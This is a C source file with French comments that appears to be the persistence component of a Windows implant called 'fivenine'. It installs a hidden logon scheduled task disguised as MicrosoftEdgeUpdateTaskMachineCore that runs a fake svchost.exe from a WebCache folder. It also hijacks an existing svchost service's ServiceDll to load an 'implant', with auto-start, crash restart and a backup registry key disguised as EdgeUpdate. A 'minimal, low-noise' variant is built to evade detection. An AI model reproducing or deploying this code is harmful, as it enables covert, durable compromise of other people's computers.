#include <windows.h>
#include <winreg.h>
#include <shlobj.h>
#include <stdio.h>
#include <string.h>
#include "fivenine.h"

#define TASK_NAME "MicrosoftEdgeUpdateTaskMachineCore"

/* Clé de sauvegarde : chemins plausibles (mime le pattern EdgeUpdate),
 * discrets et accessibles en lecture/écriture par l'admin ET par SYSTEM. */
#define SVC_BACKUP_KEY "SOFTWARE\\Microsoft\\EdgeUpdate\\Clients\\{8A69D345-D564-463C-AFF1-A69D9E530F96}"

/* Services critiques ou sensibles qu'on refuse de détourner. */
static const char *SVC_BLOCKLIST[] = {
    "wuauserv", "BITS", "Themes", "EventLog", "Schedule", "DcomLaunch",
    "RpcSs", "RpcEptMapper", "Dhcp", "Dnscache", "LanmanServer",
    "LanmanWorkstation", "Netman", "NlaSvc", "WinDefend",
    "SecurityHealthService", "mpssvc", "WlanSvc", "ShellHWDetection",
    "AudioEndpointBuilder", "Audiosrv", "CryptSvc", "DeviceInstall",
    "DsmSvc", "gpsvc", "iphlpsvc", "lmhosts", "netprofm", "nsi",
    "PlugPlay", "Power", "ProfSvc", "SamSs", "SENS", "Spooler",
    "SysMain", "UserManager", "W32Time", "Winmgmt", "WpnService",
    "AppXSvc", "StateRepository", "CDPSvc", "WSearch", "Wecsvc",
    "FontCache", "TermService", "BrokerInfrastructure",
    "CoreMessagingRegistrar", "LSM", "StorSvc", "TimeBrokerSvc",
    "TokenBroker", "WdiServiceHost", "WdiSystemHost", "WinHttpAutoProxySvc",
    "WudfSvc", "MapsBroker", "UsoSvc", "hidserv", "bthserv", "BFE",
    "KeyIso", "MSiSCSI", "VSS", "SessionEnv", "seclogon", "TapiSrv",
    "Appinfo", "CscService", "Netlogon", "wmiApSrv", "RasMan",
    "WbioSrvc", "TrkWks", "DusmSvc", "EventSystem", "OneSyncSvc",
    "WpnUserService", "UmRdpService", "SstpSvc", "QWAVE",
    NULL
};

static int svc_is_blocked(const char *name) {
    for (int i = 0; SVC_BLOCKLIST[i]; i++) {
        if (_stricmp(name, SVC_BLOCKLIST[i]) == 0) return 1;
    }
    return 0;
}

void RunSilentCommand(const char *command) {
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    ZeroMemory(&pi, sizeof(pi));

    CreateProcessA(NULL, (LPSTR)command, NULL, NULL, FALSE,
                   CREATE_NO_WINDOW | DETACHED_PROCESS,
                   NULL, NULL, &si, &pi);

    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (pi.hThread) CloseHandle(pi.hThread);
}

int fivenine_install(void)
{
    char localappdata[MAX_PATH];
    GetEnvironmentVariableA("LOCALAPPDATA", localappdata, MAX_PATH);

    char hidden_exe[MAX_PATH];
    snprintf(hidden_exe, MAX_PATH, "%s\\Microsoft\\Windows\\WebCache\\svchost.exe", localappdata);

    char cmd[1024];
    // On utilise 'cmd /c' pour être sûr que la commande passe
    snprintf(cmd, sizeof(cmd),
             "cmd.exe /c schtasks /create /tn \"MicrosoftEdgeUpdateTaskMachineCore\" /tr \"\\\"%s\\\"\" /sc onlogon /f",
             hidden_exe);

    STARTUPINFOA si = { 0 };
    PROCESS_INFORMATION pi = { 0 };
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    if (!CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
                   CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        return -1;
                   }

    WaitForSingleObject(pi.hProcess, 5000);
    DWORD exit_code = 0;
    GetExitCodeProcess(pi.hProcess, &exit_code);

    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    return (int)exit_code;
}

int fivenine_uninstall(void)
{
    char cmd[512];
    snprintf(cmd, sizeof(cmd), "schtasks /delete /tn \"%s\" /f", TASK_NAME);

    RunSilentCommand(cmd);
    return 0;
}

int fivenine_is_installed(void)
{
    char cmd[512];
    snprintf(cmd, sizeof(cmd), "schtasks /query /tn \"%s\"", TASK_NAME);

    char full_cmd[1024];
    snprintf(full_cmd, sizeof(full_cmd), "%s > nul 2>&1", cmd);

    int rc = system(full_cmd);
    return (rc == 0) ? 1 : 0;
}

/* ==========================================================
 * PERSISTANCE SERVICE MINIMALE (SVC_PERSIST_MIN) — faible bruit
 * ========================================================== */

/* définie plus bas (section ServiceDll hijack) */
static int svc_read_servicedll(const char *svc_name, char *dll_out, size_t dll_len,
                               DWORD *type_out);

/* État original gardé EN MÉMOIRE (pas de backup registre séparé). */
static char  g_min_svc_name[256];
static char  g_min_orig_dll[MAX_PATH];
static DWORD g_min_orig_dll_type = REG_EXPAND_SZ;

/* Comme svc_write_servicedll mais restaure le type registre d'origine. */
static int svc_write_servicedll_typed(const char *svc_name, const char *dll_path,
                                      DWORD reg_type) {
    char subkey[512];
    snprintf(subkey, sizeof(subkey),
             "SYSTEM\\CurrentControlSet\\Services\\%s\\Parameters", svc_name);

    HKEY hk;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, subkey, 0, KEY_SET_VALUE, &hk)
        != ERROR_SUCCESS)
        return -1;

    LONG rc = RegSetValueExA(hk, "ServiceDll", 0, reg_type,
                             (const BYTE *)dll_path,
                             (DWORD)(strlen(dll_path) + 1));
    RegCloseKey(hk);
    return (rc == ERROR_SUCCESS) ? 0 : -1;
}

/* Candidat MINIMAL : svchost arrêté, non désactivé, hors blocklist,
 * DÉJÀ SERVICE_AUTO_START, avec ServiceDll. */
static int svc_find_candidate_min(SC_HANDLE scm, char *name_out, size_t name_len,
                                  char *dll_out, size_t dll_len,
                                  DWORD *dll_type_out) {
    DWORD needed = 0, returned = 0;
    EnumServicesStatusExA(scm, SC_ENUM_PROCESS_INFO,
                          SERVICE_WIN32_OWN_PROCESS | SERVICE_WIN32_SHARE_PROCESS,
                          SERVICE_STATE_ALL, NULL, 0, &needed, &returned,
                          NULL, NULL);
    if (needed == 0) return -1;

    ENUM_SERVICE_STATUS_PROCESSA *svcs =
        (ENUM_SERVICE_STATUS_PROCESSA *)malloc(needed);
    if (!svcs) return -1;

    if (!EnumServicesStatusExA(scm, SC_ENUM_PROCESS_INFO,
                               SERVICE_WIN32_OWN_PROCESS | SERVICE_WIN32_SHARE_PROCESS,
                               SERVICE_STATE_ALL, (LPBYTE)svcs, needed, &needed,
                               &returned, NULL, NULL)) {
        free(svcs);
        return -1;
    }

    int found = -1;
    for (DWORD i = 0; i < returned; i++) {
        const char *name = svcs[i].lpServiceName;
        if (svcs[i].ServiceStatusProcess.dwCurrentState != SERVICE_STOPPED)
            continue;
        if (svc_is_blocked(name))
            continue;

        SC_HANDLE svc = OpenServiceA(scm, name, SERVICE_QUERY_CONFIG);
        if (!svc) continue;

        QUERY_SERVICE_CONFIGA *cfg = NULL;
        DWORD cfg_needed = 0;
        QueryServiceConfigA(svc, NULL, 0, &cfg_needed);
        if (cfg_needed > 0) {
            cfg = (QUERY_SERVICE_CONFIGA *)malloc(cfg_needed);
            if (cfg && QueryServiceConfigA(svc, cfg, cfg_needed, &cfg_needed)) {
                if (cfg->dwStartType == SERVICE_AUTO_START &&       /* déjà auto */
                    cfg->dwStartType != SERVICE_DISABLED &&
                    cfg->lpBinaryPathName &&
                    strstr(cfg->lpBinaryPathName, "svchost.exe") != NULL) {
                    if (svc_read_servicedll(name, dll_out, dll_len,
                                            dll_type_out) == 0) {
                        strncpy(name_out, name, name_len - 1);
                        name_out[name_len - 1] = '\0';
                        found = 0;
                    }
                }
            }
            free(cfg);
        }
        CloseServiceHandle(svc);
        if (found == 0) break;
    }
    free(svcs);
    return found;
}

int fivenine_min_svc_install(const char *dll_path, char *info_out, size_t info_len) {
    if (!dll_path || !dll_path[0]) return FSVC_MIN_ERR_MODIFY;
    if (!IsUserAnAdmin()) {
        snprintf(info_out, info_len, "prerequis: admin/SYSTEM deja present requis (pas runas)");
        return FSVC_MIN_ERR_NOT_ADMIN;
    }

    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_ENUMERATE_SERVICE);
    if (!scm) {
        snprintf(info_out, info_len, "OpenSCManager a echoue (err=%lu)", GetLastError());
        return FSVC_MIN_ERR_NO_SCM;
    }

    char svc_name[256] = {0};
    char orig_dll[MAX_PATH] = {0};
    DWORD orig_dll_type = REG_EXPAND_SZ;

    if (svc_find_candidate_min(scm, svc_name, sizeof(svc_name),
                               orig_dll, sizeof(orig_dll), &orig_dll_type) != 0) {
        CloseServiceHandle(scm);
        snprintf(info_out, info_len,
                 "aucun service svchost eligible (arrete + AUTO_START + ServiceDll) trouve");
        return FSVC_MIN_ERR_NO_CANDIDAT;
    }

    /* UNE seule ecriture : ServiceDll. Pas de changement de type demarrage. */
    if (svc_write_servicedll_typed(svc_name, dll_path, REG_EXPAND_SZ) != 0) {
        CloseServiceHandle(scm);
        snprintf(info_out, info_len, "remplacement ServiceDll impossible (err=%lu)", GetLastError());
        return FSVC_MIN_ERR_MODIFY;
    }

    /* sauvegarde EN MEMOIRE (pas de cle registre backup) pour SVC_UNPERSIST_MIN */
    strncpy(g_min_svc_name, svc_name, sizeof(g_min_svc_name) - 1);
    g_min_svc_name[sizeof(g_min_svc_name) - 1] = '\0';
    strncpy(g_min_orig_dll, orig_dll, sizeof(g_min_orig_dll) - 1);
    g_min_orig_dll[sizeof(g_min_orig_dll) - 1] = '\0';
    g_min_orig_dll_type = orig_dll_type;

    CloseServiceHandle(scm);
    snprintf(info_out, info_len,
             "svc=%s ServiceDll->implant (1 ecriture, deja AUTO_START, pas runas/schtasks/backup/restart)",
             svc_name);
    return 0;
}

int fivenine_min_svc_uninstall(char *info_out, size_t info_len) {
    if (!IsUserAnAdmin()) {
        snprintf(info_out, info_len, "prerequis: admin/SYSTEM deja present requis (pas runas)");
        return FSVC_MIN_ERR_NOT_ADMIN;
    }
    if (!g_min_svc_name[0] || !g_min_orig_dll[0]) {
        snprintf(info_out, info_len,
                 "pas d'etat original en memoire (session autre ?) -> snapshot restauration manuelle");
        return FSVC_MIN_ERR_NO_STATE;
    }

    int rc = svc_write_servicedll_typed(g_min_svc_name, g_min_orig_dll,
                                        g_min_orig_dll_type);
    snprintf(info_out, info_len, "svc=%s ServiceDll restaure (%s)",
             g_min_svc_name, rc == 0 ? "ok" : "echec");
    g_min_svc_name[0] = '\0';
    g_min_orig_dll[0] = '\0';
    return rc == 0 ? 0 : FSVC_MIN_ERR_MODIFY;
}

/* ==========================================================
 * PERSISTANCE PAR SERVICE EXISTANT (ServiceDll hijack, svchost)
 * ========================================================== */

static int svc_read_servicedll(const char *svc_name, char *dll_out, size_t dll_len,
                               DWORD *type_out) {
    char subkey[512];
    snprintf(subkey, sizeof(subkey),
             "SYSTEM\\CurrentControlSet\\Services\\%s\\Parameters", svc_name);

    HKEY hk;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, subkey, 0, KEY_QUERY_VALUE, &hk)
        != ERROR_SUCCESS)
        return -1;

    DWORD size = (DWORD)dll_len;
    LONG rc = RegQueryValueExA(hk, "ServiceDll", NULL, type_out,
                               (LPBYTE)dll_out, &size);
    RegCloseKey(hk);
    return (rc == ERROR_SUCCESS) ? 0 : -1;
}

static int svc_write_servicedll(const char *svc_name, const char *dll_path) {
    char subkey[512];
    snprintf(subkey, sizeof(subkey),
             "SYSTEM\\CurrentControlSet\\Services\\%s\\Parameters", svc_name);

    HKEY hk;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, subkey, 0, KEY_SET_VALUE, &hk)
        != ERROR_SUCCESS)
        return -1;

    /* REG_EXPAND_SZ : cohérent avec les valeurs d'origine du SCM. */
    LONG rc = RegSetValueExA(hk, "ServiceDll", 0, REG_EXPAND_SZ,
                             (const BYTE *)dll_path,
                             (DWORD)(strlen(dll_path) + 1));
    RegCloseKey(hk);
    return (rc == ERROR_SUCCESS) ? 0 : -1;
}

static int svc_save_backup(const char *svc_name, DWORD orig_start,
                           const char *orig_dll, DWORD orig_dll_type) {
    HKEY hk;
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE, SVC_BACKUP_KEY, 0, NULL, 0,
                        KEY_SET_VALUE, NULL, &hk, NULL) != ERROR_SUCCESS)
        return -1;

    LONG rc = RegSetValueExA(hk, "SvcName", 0, REG_SZ,
                             (const BYTE *)svc_name,
                             (DWORD)(strlen(svc_name) + 1));
    if (rc == ERROR_SUCCESS)
        rc = RegSetValueExA(hk, "OrigStart", 0, REG_DWORD,
                            (const BYTE *)&orig_start, sizeof(DWORD));
    if (rc == ERROR_SUCCESS)
        rc = RegSetValueExA(hk, "OrigDll", 0, orig_dll_type,
                            (const BYTE *)orig_dll,
                            (DWORD)(strlen(orig_dll) + 1));
    RegCloseKey(hk);
    return (rc == ERROR_SUCCESS) ? 0 : -1;
}

static int svc_load_backup(char *svc_name, size_t name_len, DWORD *orig_start,
                           char *orig_dll, size_t dll_len, DWORD *dll_type) {
    HKEY hk;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, SVC_BACKUP_KEY, 0, KEY_QUERY_VALUE, &hk)
        != ERROR_SUCCESS)
        return -1;

    DWORD size = (DWORD)name_len;
    if (RegQueryValueExA(hk, "SvcName", NULL, NULL, (LPBYTE)svc_name, &size)
        != ERROR_SUCCESS) {
        RegCloseKey(hk);
        return -1;
    }
    size = sizeof(DWORD);
    if (RegQueryValueExA(hk, "OrigStart", NULL, NULL, (LPBYTE)orig_start, &size)
        != ERROR_SUCCESS) {
        RegCloseKey(hk);
        return -1;
    }
    size = (DWORD)dll_len;
    if (RegQueryValueExA(hk, "OrigDll", NULL, dll_type, (LPBYTE)orig_dll, &size)
        != ERROR_SUCCESS) {
        RegCloseKey(hk);
        return -1;
    }
    RegCloseKey(hk);
    return 0;
}

static int svc_delete_backup(void) {
    LONG rc = RegDeleteKeyA(HKEY_LOCAL_MACHINE, SVC_BACKUP_KEY);
    return (rc == ERROR_SUCCESS || rc == ERROR_FILE_NOT_FOUND) ? 0 : -1;
}

/* Cherche un candidat : service svchost (WIN32_SHARE_PROCESS, binaire
 * svchost.exe), arrêté, non désactivé, non bloqué, doté d'un ServiceDll. */
static int svc_find_candidate(SC_HANDLE scm, char *name_out, size_t name_len,
                              char *dll_out, size_t dll_len,
                              DWORD *dll_type_out, DWORD *start_out) {
    DWORD needed = 0, returned = 0;
    EnumServicesStatusExA(scm, SC_ENUM_PROCESS_INFO,
                          SERVICE_WIN32_OWN_PROCESS | SERVICE_WIN32_SHARE_PROCESS,
                          SERVICE_STATE_ALL, NULL, 0, &needed, &returned,
                          NULL, NULL);
    if (needed == 0) return -1;

    ENUM_SERVICE_STATUS_PROCESSA *svcs =
        (ENUM_SERVICE_STATUS_PROCESSA *)malloc(needed);
    if (!svcs) return -1;

    if (!EnumServicesStatusExA(scm, SC_ENUM_PROCESS_INFO,
                               SERVICE_WIN32_OWN_PROCESS | SERVICE_WIN32_SHARE_PROCESS,
                               SERVICE_STATE_ALL, (LPBYTE)svcs, needed, &needed,
                               &returned, NULL, NULL)) {
        free(svcs);
        return -1;
    }

    int found = -1;
    for (DWORD i = 0; i < returned; i++) {
        const char *name = svcs[i].lpServiceName;
        if (svcs[i].ServiceStatusProcess.dwCurrentState != SERVICE_STOPPED)
            continue;
        if (svc_is_blocked(name))
            continue;

        SC_HANDLE svc = OpenServiceA(scm, name, SERVICE_QUERY_CONFIG);
        if (!svc) continue;

        QUERY_SERVICE_CONFIGA *cfg = NULL;
        DWORD cfg_needed = 0;
        QueryServiceConfigA(svc, NULL, 0, &cfg_needed);
        if (cfg_needed > 0) {
            cfg = (QUERY_SERVICE_CONFIGA *)malloc(cfg_needed);
            if (cfg && QueryServiceConfigA(svc, cfg, cfg_needed, &cfg_needed)) {
                if (cfg->dwStartType != SERVICE_DISABLED &&
                    cfg->lpBinaryPathName &&
                    strstr(cfg->lpBinaryPathName, "svchost.exe") != NULL) {
                    if (svc_read_servicedll(name, dll_out, dll_len,
                                            dll_type_out) == 0) {
                        strncpy(name_out, name, name_len - 1);
                        name_out[name_len - 1] = '\0';
                        *start_out = cfg->dwStartType;
                        found = 0;
                    }
                }
            }
            free(cfg);
        }
        CloseServiceHandle(svc);
        if (found == 0) break;
    }
    free(svcs);
    return found;
}

static int svc_set_failure_restart(SC_HANDLE svc, int enable) {
    SERVICE_FAILURE_ACTIONSA sfa;
    SC_ACTION act;
    ZeroMemory(&sfa, sizeof(sfa));
    ZeroMemory(&act, sizeof(act));

    if (enable) {
        act.Type = SC_ACTION_RESTART;
        act.Delay = 5000; /* relance automatique 5 s après un arrêt brutal */
        sfa.dwResetPeriod = 86400;
        sfa.cActions = 1;
        sfa.lpsaActions = &act;
    } else {
        act.Type = SC_ACTION_NONE;
        sfa.cActions = 1;
        sfa.lpsaActions = &act;
    }
    return ChangeServiceConfig2A(svc, SERVICE_CONFIG_FAILURE_ACTIONS, &sfa)
               ? 0 : -1;
}

int fivenine_svc_install(const char *dll_path, char *info_out, size_t info_len) {
    if (!dll_path || !dll_path[0]) return -1;
    if (!IsUserAnAdmin()) {
        snprintf(info_out, info_len, "prerequis: droits administrateur requis");
        return FSVC_ERR_NOT_ADMIN;
    }

    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_ENUMERATE_SERVICE);
    if (!scm) {
        snprintf(info_out, info_len, "OpenSCManager a echoue (err=%lu)",
                 GetLastError());
        return FSVC_ERR_NO_SCM;
    }

    char svc_name[256] = {0};
    char orig_dll[MAX_PATH] = {0};
    DWORD orig_dll_type = REG_EXPAND_SZ;
    DWORD orig_start = SERVICE_DEMAND_START;

    if (svc_find_candidate(scm, svc_name, sizeof(svc_name), orig_dll,
                           sizeof(orig_dll), &orig_dll_type, &orig_start) != 0) {
        CloseServiceHandle(scm);
        snprintf(info_out, info_len,
                 "aucun service svchost eligible (arrete + ServiceDll) trouve");
        return FSVC_ERR_NO_CANDIDAT;
    }

    if (svc_save_backup(svc_name, orig_start, orig_dll, orig_dll_type) != 0) {
        CloseServiceHandle(scm);
        snprintf(info_out, info_len, "sauvegarde registre impossible (err=%lu)",
                 GetLastError());
        return FSVC_ERR_BACKUP;
    }

    if (svc_write_servicedll(svc_name, dll_path) != 0) {
        svc_delete_backup();
        CloseServiceHandle(scm);
        snprintf(info_out, info_len,
                 "remplacement ServiceDll impossible (err=%lu)", GetLastError());
        return FSVC_ERR_MODIFY;
    }

    SC_HANDLE svc = OpenServiceA(scm, svc_name,
                                 SERVICE_CHANGE_CONFIG | SERVICE_START |
                                 SERVICE_QUERY_STATUS);
    if (!svc) {
        svc_delete_backup();
        CloseServiceHandle(scm);
        snprintf(info_out, info_len, "OpenService a echoue (err=%lu)",
                 GetLastError());
        return FSVC_ERR_MODIFY;
    }

    /* Démarrage automatique au boot + reprise sur arrêt brutal. */
    ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, SERVICE_AUTO_START,
                         SERVICE_NO_CHANGE, NULL, NULL, NULL, NULL, NULL,
                         NULL, NULL);
    svc_set_failure_restart(svc, 1);

    int rc = FSVC_ERR_START;
    if (StartServiceA(svc, 0, NULL) || GetLastError() == ERROR_SERVICE_ALREADY_RUNNING) {
        /* Attend que le service passe RUNNING (max 15 s). */
        SERVICE_STATUS ss = {0};
        for (int i = 0; i < 30; i++) {
            if (QueryServiceStatus(svc, &ss) &&
                ss.dwCurrentState == SERVICE_RUNNING) {
                rc = 0;
                break;
            }
            if (ss.dwCurrentState == SERVICE_STOPPED) break;
            Sleep(500);
        }
    }
    CloseServiceHandle(svc);
    CloseServiceHandle(scm);

    if (rc == 0)
        snprintf(info_out, info_len,
                 "svc=%s hijacke: ServiceDll->implant, demarrage auto, "
                 "reprise sur echec activee", svc_name);
    else
        snprintf(info_out, info_len,
                 "svc=%s hijacke mais echec au demarrage (err=%lu)",
                 svc_name, GetLastError());
    return rc;
}

int fivenine_svc_uninstall(char *info_out, size_t info_len) {
    char svc_name[256] = {0};
    char orig_dll[MAX_PATH] = {0};
    DWORD orig_dll_type = REG_EXPAND_SZ;
    DWORD orig_start = SERVICE_DEMAND_START;

    if (!IsUserAnAdmin()) {
        snprintf(info_out, info_len, "prerequis: droits administrateur requis");
        return FSVC_ERR_NOT_ADMIN;
    }

    if (svc_load_backup(svc_name, sizeof(svc_name), &orig_start, orig_dll,
                        sizeof(orig_dll), &orig_dll_type) != 0) {
        snprintf(info_out, info_len, "aucune sauvegarde de service trouvee");
        return -1;
    }

    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) {
        snprintf(info_out, info_len, "OpenSCManager a echoue (err=%lu)",
                 GetLastError());
        return FSVC_ERR_NO_SCM;
    }

    SC_HANDLE svc = OpenServiceA(scm, svc_name,
                                 SERVICE_STOP | SERVICE_QUERY_STATUS |
                                 SERVICE_CHANGE_CONFIG);
    if (svc) {
        SERVICE_STATUS ss;
        ControlService(svc, SERVICE_CONTROL_STOP, &ss);
        for (int i = 0; i < 20; i++) { /* max 10 s */
            if (QueryServiceStatus(svc, &ss) &&
                ss.dwCurrentState == SERVICE_STOPPED)
                break;
            Sleep(500);
        }
        /* Restauration de l'état d'origine. */
        ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, orig_start,
                             SERVICE_NO_CHANGE, NULL, NULL, NULL, NULL, NULL,
                             NULL, NULL);
        svc_set_failure_restart(svc, 0);
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);

    svc_write_servicedll(svc_name, orig_dll);
    svc_delete_backup();

    snprintf(info_out, info_len,
             "svc=%s restaure (ServiceDll + demarrage d'origine)", svc_name);
    return 0;
}